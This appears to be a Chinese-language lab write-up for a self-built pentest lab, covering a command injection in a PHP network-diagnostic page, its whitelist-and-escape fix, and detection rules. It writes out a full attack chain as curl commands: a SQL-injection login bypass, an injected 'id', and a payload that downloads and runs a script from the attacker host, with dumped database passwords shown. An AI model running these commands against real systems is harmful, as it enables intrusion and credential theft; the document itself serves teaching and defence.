# 第二步（再补）：网络诊断页的命令注入

日期：2026-12-13

## 为什么要加这一页

第三步做横向移动时，用的是 `docker exec -i lab-web php < 脚本` 来模拟"攻击者已经在 web 上有命令执行"。
那是个假设，不是打出来的。

这一页补上真正的那一环：一个**命令注入**漏洞，攻击者从 HTTP 就能在 web 上执行任意命令。
有了它，第三步就不再是模拟——整条链全部通过 HTTP 完成。

## 漏洞在哪

`web/src/tools.php`（漏洞版）是一个"网络诊断"页：输入域名，调用 `getent hosts` 看解析结果。
运维排查内网连通性常用这种小工具，真实系统里很常见。

```php
// 用户输入没做任何处理就拼进了 shell 命令
$out = shell_exec('getent hosts ' . $host . ' 2>&1');
```

正常输入 `10.10.20.50`，执行的是 `getent hosts 10.10.20.50`；
攻击者输入 `127.0.0.1; id`，执行的就变成两条命令：`getent hosts 127.0.0.1` 然后 `id`。
分号、管道 `|`、`$()`、反引号都是命令分隔符，随便一个都能用。

页面要求登录，所以前面要先做一步登录页的注入绕过（见 `docs/step2-login.md`）——
两个漏洞串起来，才是完整的入口。

## 修复版怎么改

`web/src/tools.fixed.php` 用了两层，**两层是叠加的**：

```php
// 第一层：白名单。只放行域名/IP 会出现的字符
if (!preg_match('/^[A-Za-z0-9.\-]+$/', $host)) {
    $error = '只支持域名或 IP（字母、数字、点、短横线）';
} else {
    // 第二层：转义兜底。就算白名单被绕过，整个参数也只会被当成一个数据
    $out = shell_exec('getent hosts ' . escapeshellarg($host) . ' 2>&1');
}
```

为什么用白名单而不是"过滤分号"：黑名单永远会漏（少写一个 `|` 就破了），
白名单是"只有这些能用"，天生更严。第二层 `escapeshellarg` 是兜底，
万一哪天有人把白名单改宽了，转义还在。

## 实测对照

| 输入 | 漏洞版 | 修复版 |
|---|---|---|
| `10.10.20.50`（正常） | 200，返回 `10.10.20.50  lab-db.seclab_intranet` | 200，同样结果 |
| `127.0.0.1; id` | 200，输出里多出 `uid=33(www-data) gid=33(www-data) groups=33(www-data)` | 200，「只支持域名或 IP」 |
| `127.0.0.1; curl … \| sh` | 可以下载并执行任意脚本 | 被白名单挡住 |

漏洞版的实际返回：

```
    127.0.0.1       localhost
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

第一行是正常的解析结果，第二行就是被注入执行的 `id`——命令以 web 进程的身份（www-data）执行了。

## 真实攻击链：从 HTTP 一路打到内网数据库

把这一页和登录页的注入串起来，整条链不再需要 `docker exec`：

```bash
# 1. 登录页注入绕过，拿一个 admin 会话
curl -s -c /tmp/r.jar -o /dev/null --data-urlencode "username=admin' -- " -d "password=x" http://10.10.10.20/login.php

# 2. 命令注入，确认能执行命令
curl -s -b /tmp/r.jar -G --data-urlencode 'host=127.0.0.1; id' http://10.10.10.20/tools.php

# 3. 让 web 从攻击机下载脚本并执行（攻击机先起个 HTTP 服务）
curl -s -b /tmp/r.jar -G --data-urlencode \
  'host=127.0.0.1; curl -s http://10.10.10.10:8000/pivot.php -o /tmp/p.php; php /tmp/p.php' \
  http://10.10.10.20/tools.php
```

第 3 步的返回（节选）：

```
连接成功：mysql:host=10.10.20.50;port=3306;charset=utf8mb4  账号 root / 口令 labroot
发起连接的容器：web（10.10.10.20）

--- 当前身份 ---
db_user=root@10.10.20.20  db_host=db  port=3306  version=8.0.46

--- 用户表（含明文口令） ---
id=1  username=admin  password=admin123  role=admin
id=2  username=zhangsan  password=pass123  role=user
id=3  username=lisi  password=pass456  role=user
```

注意最后这条命令里的两段：先 `curl` 下载，再 `php` 执行——这是真实渗透里最常见的"落地脚本"套路。
command 注入给了我们 web 上的命令执行，web 又能连内网，于是内网数据库就暴露了。

## 蓝队能不能看见

能，而且相当显眼。web 访问日志里 payload 原样留着：

```
10.10.10.10 - - [13/Dec/2026:10:33:27 +0000] "GET /tools.php?host=127.0.0.1%3b+id HTTP/1.1" 200 1240
10.10.10.10 - - [13/Dec/2026:10:33:27 +0000] "GET /tools.php?host=127.0.0.1%3b+curl+-s+http%3a%2f%2f10.10.10.10%3a8000%2fpivot.php+-o+%2ftmp%2fp.php%3b+php+%2ftmp%2fp.php HTTP/1.1" 200 4223
```

`%3b` 就是分号 `;`，`%3a%2f%2f` 是 `://`。检测脚本里对应两条规则：

- **R15**：URL 参数里出现命令分隔符（`;`、`|`、反引号、`$(`），当前命中 6 条
- **R16**：URL 里同时出现 `curl`/`wget` 和 `http`（典型的落地脚本），当前命中 1 条

这两条规则不需要额外配置，`scripts/step4-detect.sh` 里就有。

## 局限

- 页面只允许已登录用户访问，所以完整利用要先用登录页的注入绕过——这正好演示了"漏洞叠加"。
- 没有做文件上传或反序列化，命令注入是最短、最好讲的那条路。
- 修复版只对这一个参数做了防护；真实系统里所有拼接进 shell 的地方都得改。
